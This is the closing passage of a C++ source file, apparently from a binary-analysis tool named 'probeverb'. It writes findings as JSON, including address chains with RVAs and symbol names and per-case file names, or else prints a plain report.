            if (!f.via.empty()) js << ",\"via\":\"" << JsonEsc(f.via) << "\"";
            if (!f.offsetOrigin.empty()) js << ",\"offset_origin\":\"" << JsonEsc(f.offsetOrigin) << "\"";
            if (f.fieldParent >= 0) js << ",\"field\":{\"parent\":" << f.fieldParent << ",\"off\":" << f.fieldOff << ",\"width\":" << f.fieldWidth << "}";
            if (f.slotOff) js << ",\"slot_off\":" << f.slotOff;
            js << ",\"explain\":\"" << JsonEsc(f.explain) << "\""
               << ",\"case_file\":\"" << JsonEsc(opt.outDir + "/" + [&] { char c[32]; snprintf(c, sizeof c, "case-%04zu.json", i + 1); return std::string(c); }()) << "\""
               << ",\"chain\":[";
            for (size_t k = 0; k < f.chain.size(); ++k)
                js << (k ? "," : "") << "{\"va\":" << H(f.chain[k]) << ",\"rva\":" << H(f.chain[k] >= base ? f.chain[k] - base : 0)
                   << ",\"at\":\"" << JsonEsc(opt.nameAt(f.chain[k])) << "\""
                   << ",\"to\":\"" << JsonEsc(k < f.chainTo.size() ? opt.nameAt(f.chainTo[k]) : std::string()) << "\"}";
            js << "]}";
        }
        js << "]}";
        std::cout << js.str() << "\n";
    } else {
        PrintReport(opt, res);
    }
    return 0;
}

} // namespace probeverb
